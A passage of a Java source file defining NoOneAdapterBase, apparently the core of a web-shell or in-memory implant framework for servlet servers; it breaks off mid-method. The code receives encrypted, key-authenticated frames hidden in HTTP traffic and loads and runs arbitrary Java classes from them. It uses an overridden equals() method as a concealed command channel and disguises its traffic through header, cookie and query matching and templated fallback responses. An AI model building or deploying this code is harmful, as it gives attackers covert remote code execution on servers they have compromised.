package com.noone.javagen.adapter;

import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.URLDecoder;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.Locale;
import java.util.zip.GZIPInputStream;

public abstract class NoOneAdapterBase extends ClassLoader {

    protected static final int NN_MIN_FRAME_SIZE = 76;
    protected static final int NN_MAX_FRAME_SIZE = 1048652;
    protected static final int NN_MIN_DUPLEX_UP_SIZE = 52;

    protected volatile Object connector;
    private static volatile Object sharedConnector;
    private static volatile byte[] sharedConnectorDigest;
    private static volatile Object streamBridge;

    protected static String cfgTrafficName;
    protected static String cfgTrafficValue;
    protected static String cfgRequestMethod;
    protected static String cfgRequestContentType;
    protected static String cfgRequestFieldName;
    protected static String cfgReqLeftAnchor;
    protected static String cfgReqRightAnchor;
    protected static int cfgMaxEncodedBodyBytes;
    protected static int cfgRespStatus;
    protected static String cfgRespContentType;
    protected static String[] cfgRespHeaders;
    protected static boolean cfgRespHasCacheControl;
    protected static String cfgRespCarrierField;
    protected static String cfgRespTemplatePrefix;
    protected static String cfgRespTemplateSuffix;
    protected static int cfgFallbackStatus;
    protected static String cfgFallbackContentType;
    protected static String cfgFallbackBody;

    private static final Object[] TRANSFERS = new Object[4];
    private static Object[] frameTransfers;
    private static Object[] respTransfers;
    private static final byte[][] REPLAY_NONCES = new byte[256][];
    private static final SecureRandom NN_RANDOM = new SecureRandom();
    private static final byte[] BOOT_ID = new byte[8];
    private static volatile byte[][] cachedKeys;
    private static int replayCursor;

    static {
        NN_RANDOM.nextBytes(BOOT_ID);
    }

    protected String cfgTrafficMode() {
        return "header";
    }

    protected String[] cfgReqMatchRules() {
        return new String[0];
    }

    protected String cfgRespEncoding() {
        return "raw";
    }

    protected NoOneAdapterBase() {
        super(resolveParentLoader());
    }

    protected static ClassLoader resolveParentLoader() {
        ClassLoader cl = NoOneAdapterBase.class.getClassLoader();
        return cl != null ? cl : Thread.currentThread().getContextClassLoader();
    }

    protected Class defineBootstrapClass(String className, byte[] bytes) {
        try {
            java.lang.reflect.Constructor ctor = getClass().getDeclaredConstructor(new Class[0]);
            ctor.setAccessible(true);
            return ((NoOneAdapterBase) ctor.newInstance(new Object[0])).defineClass(className, bytes, 0, bytes.length);
        } catch (Throwable error) {
            throw new IllegalStateException(error);
        }
    }

    protected boolean bootstrapConnectorCommand(Object value) {
        if (!(value instanceof Object[])) return false;
        Object[] cmd = (Object[]) value;
        if ((cmd.length == 2 || cmd.length == 3) && "bootstrap_connector".equals(cmd[0]) && cmd[1] != null) {
            byte[] nextDigest = cmd.length == 3 && cmd[2] instanceof byte[] ? (byte[]) cmd[2] : null;
            Object oldConn = null;
            Object oldBridge = null;
            synchronized (getClass()) {
                if (sharedConnector != null && (nextDigest == null || Arrays.equals(sharedConnectorDigest, nextDigest))) {
                    connector = sharedConnector;
                    return true;
                }
                oldConn = sharedConnector;
                oldBridge = streamBridge;
                sharedConnector = cmd[1];
                sharedConnectorDigest = nextDigest;
                streamBridge = null;
                connector = sharedConnector;
                if (oldConn != null) {
                    new SecureRandom().nextBytes(BOOT_ID);
                }
            }
            if (oldBridge != null) {
                try { oldBridge.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
            }
            if (oldConn != null) {
                try { oldConn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
            }
            return true;
        }
        return false;
    }

    protected void shutdownAdapter() {
        Object oldConn;
        Object oldBridge;
        synchronized (getClass()) {
            oldConn = sharedConnector != null ? sharedConnector : connector;
            oldBridge = streamBridge;
            sharedConnector = null;
            sharedConnectorDigest = null;
            streamBridge = null;
            connector = null;
        }
        if (oldBridge != null) {
            try { oldBridge.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
        if (oldConn != null) {
            try { oldConn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
    }

    protected boolean bridgeCommand(Object value) {
        if (bootstrapConnectorCommand(value)) return true;
        if (!(value instanceof Object[])) return false;
        Object[] cmd = (Object[]) value;
        Object next = null;
        if (cmd.length == 4 && "install_bridge".equals(cmd[0])
                && cmd[1] instanceof String && cmd[2] instanceof byte[] && cmd[3] != null) {
            try {
                next = defineBootstrapClass((String) cmd[1], (byte[]) cmd[2])
                        .getConstructor(new Class[0]).newInstance(new Object[0]);
                if (!next.equals(new Object[]{"init", cmd[3]})) return false;
            } catch (Throwable error) {
                return false;
            }
        } else if (cmd.length != 1 || !"uninstall_bridge".equals(cmd[0])) {
            return false;
        }
        Object prev;
        synchronized (getClass()) {
            prev = streamBridge;
            streamBridge = next;
        }
        if (prev != null) {
            try { prev.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
        return true;
    }

    @Override
    public boolean equals(Object value) {
        return bridgeCommand(value) || super.equals(value);
    }

    protected static String cfgPskHex() {
        return "__NN_PSK_HEX__";
    }

    protected static String cfgSiteBaseIdHex() {
        return "";
    }

    protected static int cfgRuntimeFlags() {
        return 0;
    }

    protected static String cfgBridgeGroupHex() {
        byte[] siteBaseId = resolveSiteBaseId(decodeHex(cfgPskHex(), 32), cfgSiteBaseIdHex());
        if (siteBaseId == null) return "";
        char[] digits = "0123456789abcdef".toCharArray();
        StringBuilder out = new StringBuilder(24);
        for (int i = 0; i < siteBaseId.length; i++) {
            int value = siteBaseId[i] & 0xff;
            out.append(digits[value >>> 4]).append(digits[value & 15]);
        }
        return out.toString();
    }

    private static byte[] resolveSiteBaseId(byte[] psk, String siteBaseIdHex) {
        if (psk == null) return null;
        if (siteBaseIdHex == null || siteBaseIdHex.length() == 0) {
            try {
                MessageDigest md = MessageDigest.getInstance("SHA-256");
                md.update(utf8Bytes("NNEP2-EP"));
                return Arrays.copyOf(md.digest(psk), 12);
            } catch (Exception error) {
                throw new IllegalStateException(error);
            }
        }
        return decodeHex(siteBaseIdHex, 12);
    }

    private static Object[] duplexFormat() {
        return null;
    }

    protected static byte[] handleBootstrapFrameChunked(byte[] wire, Object hostHook,
                                                        String pskHex, String siteBaseIdHex, int runtimeFlags) {
        Object[] ctx = decodeBootstrapRequest(wire, pskHex, siteBaseIdHex);
        if (ctx == null) return null;
        byte[] psk = (byte[]) ctx[0];
        byte[] siteBaseId = (byte[]) ctx[1];
        byte[][] keys = (byte[][]) ctx[2];
        Object[] rq = (Object[]) ctx[3];
        int mode = ((Integer) rq[0]).intValue();
        int flags = ((Integer) rq[1]).intValue();
        byte[] plain = (byte[]) rq[4];
        if ((flags & 0x20) == 0) {
            if (sharedConnector != null || (flags & 0x40) != 0) return null;
            return challenge(rq, keys, runtimeFlags);
        }
        if (mode != 0) return null;
        if (plain.length < 6 || beInt(plain, 0) != 0x4e4e4253 || plain[4] != 5) return null;
        int op = plain[5] & 255;
        if (op == 4) {
            if (sharedConnector == null) return challenge(rq, keys, runtimeFlags);
            return pullStashedResponse(rq, keys, plain);
        }
        if (plain.length < 56) return bootstrapError(rq, keys, "chunk_invalid");
        if (op == 3) {
            if (sharedConnector == null) return challenge(rq, keys, runtimeFlags);
            return handleChunkedFrame(rq, keys, plain);
        }
        return processStagePayload(rq, keys, psk, siteBaseId, hostHook, runtimeFlags);
    }

    protected static byte[] handleBootstrapFrame(byte[] wire, Object hostHook,
                                                 String pskHex, String siteBaseIdHex, int runtimeFlags) {
        Object[] ctx = decodeBootstrapRequest(wire, pskHex, siteBaseIdHex);
        if (ctx == null) return null;
        byte[] psk = (byte[]) ctx[0];
        byte[] siteBaseId = (byte[]) ctx[1];
        byte[][] keys = (byte[][]) ctx[2];
        Object[] rq = (Object[]) ctx[3];
        int mode = ((Integer) rq[0]).intValue();
        int flags = ((Integer) rq[1]).intValue();
        byte[] plain = (byte[]) rq[4];
        if ((flags & 0x20) == 0) {
            if (sharedConnector != null || (flags & 0x40) != 0) return null;
            return challenge(rq, keys, runtimeFlags);
        }
        if (mode != 0) return null;
        if (plain.length < 6 || beInt(plain, 0) != 0x4e4e4253 || plain[4] != 5) return null;
        return processStagePayload(rq, keys, psk, siteBaseId, hostHook, runtimeFlags);
    }

    private static Object[] decodeBootstrapRequest(byte[] wire, String pskHex, String siteBaseIdHex) {
        byte[] psk = decodeHex(pskHex, 32);
        if (psk == null) return null;
        byte[] siteBaseId = resolveSiteBaseId(psk, siteBaseIdHex);
        if (siteBaseId == null) return null;
        byte[][] keys = keys(psk, siteBaseId);
        Object[] rq = unpackFrame(wire, false, keys, true);
        if (rq == null) return null;
        return new Object[]{psk, siteBaseId, keys, rq};
    }

    private static byte[] processStagePayload(Object[] rq, byte[][] keys, byte[] psk, byte[] siteBaseId,
                                              Object hostHook, int runtimeFlags) {
        byte[] plain = (byte[]) rq[4];
        if (plain.length < 56) return bootstrapError(rq, keys, "chunk_invalid");
        int op = plain[5] & 255;
        if (op != 1 && op != 2) return bootstrapError(rq, keys, "chunk_invalid");
        int comp = plain[6] & 255;
        int metaLen = plain[7] & 255;
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        int payloadOff = 56 + metaLen;
        String metadata = "";
        if (comp <= 1 && totalChunks >= 1 && totalChunks <= 64
                && totalPayloadLen >= 0 && totalPayloadLen <= 262144 && payloadOff <= plain.length) {
            try { metadata = new String(plain, 56, metaLen, "UTF-8"); } catch (Exception ignored) { }
        }
        if (metadata.length() == 0 || metadata.length() > 255
                || metadata.indexOf('/') >= 0 || metadata.indexOf('[') >= 0 || metadata.indexOf(';') >= 0) {
            return bootstrapError(rq, keys, "chunk_invalid");
        }
        byte[] digest = Arrays.copyOfRange(plain, 24, 56);
        byte[] payload = Arrays.copyOfRange(plain, payloadOff, plain.length);
        byte[] stageBytes;
        byte[] innerWire = null;
        if (op == 2) {
            if (chunkIndex != 0 || totalChunks != 1 || payload.length < 4) {
                return bootstrapError(rq, keys, "chunk_invalid");
            }
            int connLen = beInt(payload, 0);
            if (connLen != totalPayloadLen || connLen < 0
                    || payload.length < 4 + connLen + NN_MIN_FRAME_SIZE) {
                return bootstrapError(rq, keys, "chunk_invalid");
            }
            stageBytes = Arrays.copyOfRange(payload, 4, connLen + 4);
            innerWire = Arrays.copyOfRange(payload, connLen + 4, payload.length);
        } else {
            if (chunkIndex >= totalChunks || payload.length > 262144) {
                return bootstrapError(rq, keys, "chunk_invalid");
            }
            Object staged = stageChunk(plain, digest, metadata, payload);
            if (staged instanceof String) return bootstrapError(rq, keys, (String) staged);
            if (staged instanceof Integer) {
                int nextIndex = ((Integer) staged).intValue();
                if (nextIndex < 0) return packFrame(0, 0x21, keys, rq, nnbs(8, 1));
                byte[] ack = nnbs(8, 0);
                ack[6] = (byte) (nextIndex >>> 8);
                ack[7] = (byte) nextIndex;
                return packFrame(0, 0x21, keys, rq, ack);
            }
            stageBytes = (byte[]) staged;
        }
        try {
            byte[] rawBytes = comp == 0 ? stageBytes : decompress(stageBytes);
            if (!MessageDigest.isEqual(digest, MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(rq, keys, "digest_mismatch");
            }
            Class type = ((NoOneAdapterBase) hostHook).defineBootstrapClass(metadata, rawBytes);
            Object conn = type.getConstructor(new Class[]{byte[].class, byte[].class, Integer.TYPE, Object.class})
                    .newInstance(new Object[]{psk, siteBaseId, Integer.valueOf(runtimeFlags), op == 2 ? null : hostHook});
            if (op == 2) {
                try {
                    byte[][] holder = new byte[1][];
                    if (!conn.equals(new Object[]{"frame", innerWire, holder,
                            Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                        return bootstrapError(rq, keys, "load_failed");
                    }
                    return holder[0];
                } finally {
                    try { conn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
                }
            }
            if (!hostHook.equals(new Object[]{"bootstrap_connector", conn, digest})) {
                return bootstrapError(rq, keys, "load_failed");
            }
            return packFrame(0, 0x21, keys, rq, nnbs(8, 1));
        } catch (Throwable error) {
            return bootstrapError(rq, keys, "load_failed");
        }
    }

    private static byte[] challenge(Object[] rq, byte[][] keys, int runtimeFlags) {
        byte[] ch = nnbs(24, 1);
        ch[6] = 5;
        putBeInt(ch, 8, runtimeFlags);
        putBeInt(ch, 12, 262144);
        System.arraycopy(BOOT_ID, 0, ch, 16, 8);
        return packFrame(((Integer) rq[0]).intValue(), 0x31, keys, rq, ch);
    }

    private static byte[] packFrame(int mode, int flags, byte[][] keys, Object[] rq, byte[] payload) {
        int suite = ((Integer) rq[6]).intValue();
        byte[] worker = (byte[]) rq[5];
        byte[] trace = (byte[]) rq[2];
        byte[] outerNonce = new byte[12];
        NN_RANDOM.nextBytes(outerNonce);
        byte[] nonce = new byte[12];
        NN_RANDOM.nextBytes(nonce);
        putBeInt(nonce, 0, (int) (System.currentTimeMillis() / 1000L));
        byte[] inner = new byte[48 + payload.length];
        inner[0] = keys[0][0];
        inner[1] = keys[0][1];
        inner[2] = (byte) (0x50 | (mode & 15));
        inner[3] = (byte) (flags | 1);
        inner[4] = (byte) suite;
        inner[5] = (byte) (payload.length >>> 16);
        inner[6] = (byte) (payload.length >>> 8);
        inner[7] = (byte) payload.length;
        System.arraycopy(keys[6], 0, inner, 8, 12);
        System.arraycopy(worker, 0, inner, 20, 4);
        System.arraycopy(nonce, 0, inner, 24, 12);
        System.arraycopy(trace, 0, inner, 36, 12);
        System.arraycopy(payload, 0, inner, 48, payload.length);
        byte[] out = new byte[76 + payload.length];
        System.arraycopy(outerNonce, 0, out, 0, 12);
        byte[] aad = nnAad(1, suite, inner.length, outerNonce);
        try {
            if (suite == 1) {
                byte[] ct = aesGcm(keys[3], outerNonce, aad, 19, inner, 0, inner.length, true);
                System.arraycopy(ct, 0, out, 12, ct.length);
            } else {
                byte[] enc = aesCtr(keys[3], outerNonce, inner, 0, inner.length, true);
                System.arraycopy(enc, 0, out, 12, enc.length);
                byte[] tag = hmac2(keys[4], aad, 0, 19, enc, 0, enc.length);
                System.arraycopy(tag, 0, out, 12 + enc.length, 16);
            }
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
        return out;
    }

    private static Object[] unpackFrame(byte[] wire, boolean expectResp, byte[][] keys, boolean checkReplay) {
        try {
            if (wire == null || wire.length < NN_MIN_FRAME_SIZE || wire.length > NN_MAX_FRAME_SIZE) return null;
            int innerLen = wire.length - 28;
            byte[] outerNonce = Arrays.copyOfRange(wire, 0, 12);
            byte[] tag = Arrays.copyOfRange(wire, wire.length - 16, wire.length);
            byte[] encKey = expectResp ? keys[3] : keys[1];
            byte[] macKey = expectResp ? keys[4] : keys[2];
            byte[] inner = null;
            int matchedSuite = 0;
            for (int suite = 1; suite <= 2; suite++) {
                byte[] aad = nnAad(expectResp ? 1 : 0, suite, innerLen, outerNonce);
                if (suite == 1) {
                    try {
                        inner = aesGcm(encKey, outerNonce, aad, 19, wire, 12, innerLen + 16, false);
                        matchedSuite = 1;
                        break;
                    } catch (Throwable ignored) {
                        inner = null;
                    }
                } else {
                    byte[] expected = hmac2(macKey, aad, 0, 19, wire, 12, innerLen);
                    if (MessageDigest.isEqual(Arrays.copyOf(expected, 16), tag)) {
                        inner = aesCtr(encKey, outerNonce, wire, 12, innerLen, false);
                        matchedSuite = 2;
                        break;
                    }
                }
            }
            if (inner == null || inner.length < 48) return null;
            if (inner[0] != keys[0][0] || inner[1] != keys[0][1]) return null;
            int ver = (inner[2] & 255) >>> 4;
            int mode = inner[2] & 15;
            int flags = inner[3] & 255;
            int suite = inner[4] & 255;
            if (ver != 5 || mode > 8 || suite != matchedSuite) return null;
            if (((flags & 1) != 0) != expectResp) return null;
            if (!Arrays.equals(Arrays.copyOfRange(inner, 8, 20), keys[6])) return null;
            int payloadLen = ((inner[5] & 255) << 16) | ((inner[6] & 255) << 8) | (inner[7] & 255);
            if (payloadLen < 0 || payloadLen > 1048576 || payloadLen != inner.length - 48) return null;
            byte[] nonce = Arrays.copyOfRange(inner, 24, 36);
            if (checkReplay && !expectResp) {
                long nowSec = System.currentTimeMillis() / 1000L;
                long skew = nowSec - (beInt(inner, 24) & 0xffffffffL);
                if (skew < -120L || skew > 120L || !acceptReplay(nonce)) return null;
            }
            return new Object[]{
                    Integer.valueOf(mode),
                    Integer.valueOf(flags),
                    Arrays.copyOfRange(inner, 36, 48),
                    nonce,
                    Arrays.copyOfRange(inner, 48, inner.length),
                    Arrays.copyOfRange(inner, 20, 24),
                    Integer.valueOf(suite)};
        } catch (Throwable error) {
            return null;
        }
    }

    private static boolean acceptReplay(byte[] nonce) {
        synchronized (REPLAY_NONCES) {
            for (int i = 0; i < 256; i++) {
                if (Arrays.equals(nonce, REPLAY_NONCES[i])) return false;
            }
            REPLAY_NONCES[replayCursor] = Arrays.copyOf(nonce, nonce.length);
            replayCursor = (replayCursor + 1) & 255;
            return true;
        }
    }

    private static byte[] nnAad(int dir, int suite, int len, byte[] outerNonce) {
        byte[] aad = new byte[19];
        aad[0] = 0x50;
        aad[1] = (byte) dir;
        aad[2] = (byte) suite;
        putBeInt(aad, 3, len);
        System.arraycopy(outerNonce, 0, aad, 7, 12);
        return aad;
    }

    private static byte[] aesGcm(byte[] key16, byte[] nonce12, byte[] aad, int aadLen,
                                 byte[] src, int off, int len, boolean enc) throws Exception {
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        Object spec = Class.forName("javax.crypto.spec.GCMParameterSpec")
                .getConstructor(new Class[]{Integer.TYPE, byte[].class})
                .newInstance(new Object[]{Integer.valueOf(128), nonce12});
        cipher.init(enc ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(key16, "AES"), (java.security.spec.AlgorithmParameterSpec) spec);
        cipher.getClass().getMethod("updateAAD", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE})
                .invoke(cipher, new Object[]{aad, Integer.valueOf(0), Integer.valueOf(aadLen)});
        return cipher.doFinal(src, off, len);
    }

    private static byte[] aesCtr(byte[] key16, byte[] nonce12, byte[] src, int off, int len,
                                 boolean enc) throws Exception {
        if (len == 0) return new byte[0];
        Cipher cipher = Cipher.getInstance("AES/CTR/NoPadding");
        byte[] iv = new byte[16];
        System.arraycopy(nonce12, 0, iv, 0, 12);
        iv[15] = 1;
        cipher.init(enc ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(key16, "AES"), new IvParameterSpec(iv));
        return cipher.doFinal(src, off, len);
    }

    private static Object stageChunk(byte[] plain, byte[] digest, String metadata, byte[] payload) {
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        int comp = plain[6] & 255;
        byte[] transferId = Arrays.copyOfRange(plain, 8, 16);
        synchronized (TRANSFERS) {
            if (sharedConnector != null && Arrays.equals(sharedConnectorDigest, digest)) return Integer.valueOf(-1);
            long now = System.currentTimeMillis();
            int slot = -1;
            int freeSlot = -1;
            for (int i = 0; i < 4; i++) {
                Object[] t = (Object[]) TRANSFERS[i];
                if (t != null && now - ((Long) t[5]).longValue() > 60000L) {
                    TRANSFERS[i] = null;
                    t = null;
                }
                if (t == null) {
                    if (freeSlot < 0) freeSlot = i;
                } else if (slot < 0 && Arrays.equals((byte[]) t[0], transferId)) {
                    int[] meta = (int[]) t[2];
                    if (Arrays.equals((byte[]) t[1], digest) && meta[0] == totalChunks
                            && meta[1] == totalPayloadLen && meta[2] == comp && t[3].equals(metadata)) {
                        slot = i;
                    } else {
                        TRANSFERS[i] = null;
                        if (freeSlot < 0) freeSlot = i;
                    }
                }
            }
            if (slot < 0) {
                if (freeSlot < 0) return "transfer_limit";
                slot = freeSlot;
                TRANSFERS[slot] = new Object[]{transferId, digest,
                        new int[]{totalChunks, totalPayloadLen, comp}, metadata, new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] transfer = (Object[]) TRANSFERS[slot];
            transfer[5] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) transfer[4];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], payload)) {
                TRANSFERS[slot] = null;
                return "chunk_invalid";
            }
            chunks[chunkIndex] = payload;
            int total = 0;
            for (int i = 0; i < totalChunks; i++) {
                if (chunks[i] == null) return Integer.valueOf(i);
                total += chunks[i].length;
            }
            TRANSFERS[slot] = null;
            if (total != totalPayloadLen) return "chunk_invalid";
            byte[] stageBytes = new byte[totalPayloadLen];
            for (int i = 0, off = 0; i < totalChunks; i++) {
                System.arraycopy(chunks[i], 0, stageBytes, off, chunks[i].length);
                off += chunks[i].length;
            }
            return stageBytes;
        }
    }

    private static byte[] decompress(byte[] data) throws IOException {
        GZIPInputStream in = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream(Math.min(data.length * 2, 262144));
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) >= 0) {
                if (out.size() + n > 262144) throw new IOException();
                out.write(buf, 0, n);
            }
            return out.toByteArray();
        } finally {
            in.close();
        }
    }

    private static byte[][] keys(byte[] psk, byte[] siteBaseId) {
        byte[][] cur = cachedKeys;
        if (cur != null && Arrays.equals(psk, cur[5]) && Arrays.equals(siteBaseId, cur[6])) return cur;
        byte[] prk = hmac(siteBaseId, psk, psk.length);
        byte[][] res = new byte[][]{
                Arrays.copyOf(hmac(prk, utf8Bytes("nnep5/magic\1"), 12), 2),
                Arrays.copyOf(hmac(prk, utf8Bytes("nnep5/c2e/enc\1"), 14), 16),
                hmac(prk, utf8Bytes("nnep5/c2e/mac\1"), 14),
                Arrays.copyOf(hmac(prk, utf8Bytes("nnep5/e2c/enc\1"), 14), 16),
                hmac(prk, utf8Bytes("nnep5/e2c/mac\1"), 14),
                psk, siteBaseId};
        cachedKeys = res;
        return res;
    }

    private static byte[] nnbs(int size, int b5) {
        byte[] b = new byte[size];
        putBeInt(b, 0, 0x4e4e4253);
        b[4] = 5;
        b[5] = (byte) b5;
        return b;
    }

    private static byte[] bootstrapError(Object[] rq, byte[][] keys, String code) {
        byte[] msg = utf8Bytes(code);
        byte[] plain = nnbs(6 + msg.length, 255);
        System.arraycopy(msg, 0, plain, 6, msg.length);
        return packFrame(0, 0x31, keys, rq, plain);
    }

    protected static byte[] decodeHex(String value, int length) {
        if (value == null) return null;
        int n = value.length();
        if (length >= 0 ? n != length * 2 : (n & 1) != 0) return null;
        byte[] out = new byte[n >>> 1];
        for (int i = 0; i < out.length; i++) {
            int hi = Character.digit(value.charAt(i * 2), 16);
            int lo = Character.digit(value.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) return null;
            out[i] = (byte) ((hi << 4) | lo);
        }
        return out;
    }

    private static byte[] hmac(byte[] key, byte[] value, int length) {
        return hmac2(key, value, 0, length, null, 0, 0);
    }

    private static byte[] hmac2(byte[] key, byte[] a, int aOff, int aLen,
                                byte[] b, int bOff, int bLen) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            if (aLen > 0) mac.update(a, aOff, aLen);
            if (bLen > 0) mac.update(b, bOff, bLen);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static int beInt(byte[] b, int o) {
        return ((b[o] & 255) << 24) | ((b[o + 1] & 255) << 16)
                | ((b[o + 2] & 255) << 8) | (b[o + 3] & 255);
    }

    private static void putBeInt(byte[] b, int o, int v) {
        b[o] = (byte) (v >>> 24);
        b[o + 1] = (byte) (v >>> 16);
        b[o + 2] = (byte) (v >>> 8);
        b[o + 3] = (byte) v;
    }

    protected static byte[] decodeBase64(String value) {
        return decodeB64(value, false);
    }

    protected static byte[] decodeBase64Url(String value) {
        return decodeB64(value, true);
    }

    private static byte[] decodeB64(String value, boolean strictUrl) {
        if (value == null || value.length() == 0) return new byte[0];
        int len = value.length();
        if (strictUrl) {
            int pad = value.indexOf('=');
            if (pad >= 0) {
                if (len - pad > 2 || (len & 3) != 0) return null;
                for (int i = pad; i < len; i++) {
                    if (value.charAt(i) != '=') return null;
                }
            } else if ((len & 3) == 1) {
                return null;
            }
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream((len * 3) / 4);
        int buf = 0;
        int bits = 0;
        for (int i = 0; i < len; i++) {
            char c = value.charAt(i);
            if (c == '=') break;
            int d = c >= 'A' && c <= 'Z' ? c - 'A'
                    : c >= 'a' && c <= 'z' ? c - 'a' + 26
                    : c >= '0' && c <= '9' ? c - '0' + 52
                    : (c == '+' || c == '-') ? 62
                    : (c == '/' || c == '_') ? 63 : -1;
            if (d < 0 || (strictUrl && (c == '+' || c == '/'))) {
                if (strictUrl) return null;
                continue;
            }
            buf = (buf << 6) | d;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 255);
            }
        }
        return out.toByteArray();
    }

    protected static String encodeBase64Url(byte[] value) {
        return encodeB64(value, true);
    }

    private static String encodeB64(byte[] value, boolean url) {
        if (value == null || value.length == 0) return "";
        String alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789" + (url ? "-_" : "+/");
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) {
            int a = value[i++] & 255;
            int b = value[i++] & 255;
            int c = value[i++] & 255;
            out.append(alpha.charAt(a >>> 2))
                    .append(alpha.charAt(((a & 3) << 4) | (b >>> 4)))
                    .append(alpha.charAt(((b & 15) << 2) | (c >>> 6)))
                    .append(alpha.charAt(c & 63));
        }
        int rem = value.length - i;
        if (rem == 1) {
            int a = value[i] & 255;
            out.append(alpha.charAt(a >>> 2)).append(alpha.charAt((a & 3) << 4));
            if (!url) out.append("==");
        } else if (rem == 2) {
            int a = value[i++] & 255;
            int b = value[i] & 255;
            out.append(alpha.charAt(a >>> 2))
                    .append(alpha.charAt(((a & 3) << 4) | (b >>> 4)))
                    .append(alpha.charAt((b & 15) << 2));
            if (!url) out.append('=');
        }
        return out.toString();
    }

    protected boolean matchesTraffic(HttpServletRequest req) {
        return matchesRequestShape(req);
    }

    protected boolean matchesTrafficHeader(HttpServletRequest req) {
        if (!matchesRequestShape(req)) return false;
        String name = cfgTrafficName;
        String expected = cfgTrafficValue;
        if (name == null || name.length() == 0) return false;
        Enumeration values = req.getHeaders(name);
        if (values != null) {
            boolean found = false;
            while (values.hasMoreElements()) {
                Object raw = values.nextElement();
                if (raw == null) continue;
                found = true;
                if (expected == null || expected.length() == 0 || raw.toString().indexOf(expected) >= 0) return true;
            }
            if (found) return false;
        }
        String actual = req.getHeader(name);
        return actual != null && (expected == null || expected.length() == 0 || actual.indexOf(expected) >= 0);
    }

    protected boolean matchesTrafficQuery(HttpServletRequest req) {
        String name = cfgTrafficName;
        return matchesRequestShape(req) && name != null && name.length() > 0
                && matchQuery(req.getQueryString(), name, "exact", cfgTrafficValue);
    }

    protected boolean matchesTrafficReject(HttpServletRequest req) {
        return false;
    }

    protected boolean matchesRequestShape(HttpServletRequest req) {
        return true;
    }

    protected boolean matchesRequestShapeMethod(HttpServletRequest req) {
        return streamRequest(req) || cfgRequestMethod.equalsIgnoreCase(req.getMethod());
    }

    protected boolean matchesRequestShapeContent(HttpServletRequest req) {
        if (streamRequest(req)) return true;
        String actual = req.getContentType();
        return actual != null && mediaType(actual).equalsIgnoreCase(mediaType(cfgRequestContentType));
    }

    protected boolean matchesRequestShapeMethodContent(HttpServletRequest req) {
        if (streamRequest(req)) return true;
        if (!cfgRequestMethod.equalsIgnoreCase(req.getMethod())) return false;
        String actual = req.getContentType();
        return actual != null && mediaType(actual).equalsIgnoreCase(mediaType(cfgRequestContentType));
    }

    protected static String mediaType(String value) {
        int semi = value.indexOf(';');
        return (semi < 0 ? value : value.substring(0, semi)).trim();
    }

    private boolean matchRule(HttpServletRequest req, String location, String name, String op, String expected) {
        if ("content_type".equals(location)) return streamRequest(req) || matchValue(req.getContentType(), op, expected);
        if ("path".equals(location)) return matchValue(req.getRequestURI(), op, expected);
        if ("header".equals(location)) {
            Enumeration values = req.getHeaders(name);
            boolean seen = false;
            if (values != null) {
                while (values.hasMoreElements()) {
                    Object value = values.nextElement();
                    if (value != null) {
                        seen = true;
                        if (matchValue(value.toString(), op, expected)) return true;
                    }
                }
            }
            return !seen && matchValue(req.getHeader(name), op, expected);
        }
        if ("cookie".equals(location)) {
            javax.servlet.http.Cookie[] cookies = req.getCookies();
            for (int i = 0; cookies != null && i < cookies.length; i++) {
                if (cookies[i] != null && name.equals(cookies[i].getName())
                        && matchValue(cookies[i].getValue(), op, expected)) return true;
            }
            return false;
        }
        return "query".equals(location) && matchQuery(req.getQueryString(), name, op, expected);
    }

    protected boolean matchesMapTraffic(java.util.Map map) {
        String[] rules = cfgReqMatchRules();
        if (rules != null && rules.length >= 4) {
            for (int i = 0; i + 3 < rules.length; i += 4) {
                String name = rules[i + 1];
                String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
                String expected = rules[i + 3] == null ? "" : rules[i + 3];
                Object val = lookupMapIgnoreCase(map, name);
                String actual = val == null ? null : String.valueOf(val);
                if (!matchValue(actual, op, expected)) {
                    return false;
                }
            }
            return true;
        }
        String mode = cfgTrafficMode();
        if ("none".equalsIgnoreCase(mode)) {
            return true;
        }
        String name = cfgTrafficName;
        String expected = cfgTrafficValue;
        if (name == null || name.length() == 0 || map == null) {
            return false;
        }
